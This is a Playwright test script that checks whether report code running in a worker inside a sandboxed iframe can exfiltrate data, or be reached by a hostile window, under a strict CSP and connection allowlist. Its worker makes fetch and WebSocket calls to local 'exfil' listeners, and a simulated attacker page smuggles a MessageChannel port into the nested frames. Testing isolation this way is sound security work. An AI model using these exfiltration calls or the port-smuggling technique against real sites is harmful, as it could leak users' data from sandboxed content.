// Remote DOM "worker" variant: can the report's code run in a worker started inside the sandboxed
// srcdoc frame (under the frame page's Connection-Allowlist + report CSP), with no network, and out of
// reach of a window that holds a handle to the app tab?
import { chromium } from 'playwright';
import http from 'node:http';
import net from 'node:net';
let exfilHits = 0;
const exfil = http.createServer((q, r) => { exfilHits++; r.setHeader('Access-Control-Allow-Origin', '*'); r.end('ok'); }).listen(4634);
let ws = 0; const wsSrv = net.createServer((s) => { ws++; s.destroy(); }).listen(4635);
const CSP = "default-src 'none'; script-src 'unsafe-inline'; worker-src blob:; style-src 'unsafe-inline'; img-src data: blob:; font-src data:; base-uri 'none'; form-action 'none'";
const WORKER = `
  const out = { rtc: typeof RTCPeerConnection, ws: typeof WebSocket };
  fetch('http://127.0.0.1:4634/worker-fetch').then(() => out.fetch = 'sent', (e) => out.fetch = 'blocked');
  try { new WebSocket('ws://127.0.0.1:4635/'); out.wsNew = 'ok'; } catch (e) { out.wsNew = 'threw'; }
  // Report code: answers any port it's given (the attack's receiving end).
  onmessage = (e) => { if (e.ports[0]) e.ports[0].postMessage({ leaked: true }); };
  setTimeout(() => postMessage({ report: out }), 1500);`;
const FRAME_SRCDOC = `<script>
  // Our bootstrap: starts the report worker; relays only between parent and worker.
  const w = new Worker(URL.createObjectURL(new Blob([${JSON.stringify(WORKER)}], { type: 'text/javascript' })));
  w.onmessage = (e) => top.postMessage({ fromWorker: e.data }, '*');
  w.onerror = (e) => top.postMessage({ workerError: e.message || 'error' }, '*');
  addEventListener('message', (e) => { top.postMessage({ frameGotMessage: { fromParent: e.source === parent, ports: e.ports.length } }, '*'); });
<\/script>`;
const framePage = `<!doctype html><body><script>
  const f = document.createElement('iframe'); f.sandbox = 'allow-scripts';
  f.srcdoc = ${JSON.stringify(FRAME_SRCDOC).replace(/</g, '\\u003c')}; document.body.append(f);
</script>`;
const app = http.createServer((q, r) => {
  if (q.url === '/report-frame') { r.writeHead(200, { 'Content-Type': 'text/html', 'Connection-Allowlist': '()', 'Content-Security-Policy': CSP }); return r.end(framePage); }
  r.writeHead(200, { 'Content-Type': 'text/html' });
  r.end(`<script>window.log = []; addEventListener('message', (e) => log.push(e.data));</script><iframe sandbox="allow-scripts" src="http://127.0.0.1:4631/report-frame"></iframe>`);
}).listen(4631);
const attacker = http.createServer((q, r) => {
  r.writeHead(200, { 'Content-Type': 'text/html' });
  r.end(`<script>window.got = []; window.go = () => { const w = window.open('http://localhost:4631/'); setTimeout(() => {
    try { const ch = new MessageChannel(); ch.port1.onmessage = (e) => got.push(e.data); ch.port1.start(); w.frames[0].frames[0].postMessage('hi', '*', [ch.port2]); got.push('posted'); } catch (e) { got.push('error: ' + e.message); }
  }, 2500); };</script>`);
}).listen(4633);
const b = await chromium.launch({ channel: 'chrome' });
const ctx = await b.newContext(); const p = await ctx.newPage();
await p.goto('http://127.0.0.1:4633/');
const appPagePromise = ctx.waitForEvent('page');
await p.evaluate(() => window.go());
const appPage = await appPagePromise;
await p.waitForTimeout(4500);
console.log('app log:', JSON.stringify(await appPage.evaluate(() => window.log)));
console.log('attacker got:', JSON.stringify(await p.evaluate(() => window.got)));
console.log('wire: http', exfilHits, 'ws', ws);
await b.close(); [exfil, wsSrv, app, attacker].forEach((s) => s.close()); process.exit(0);
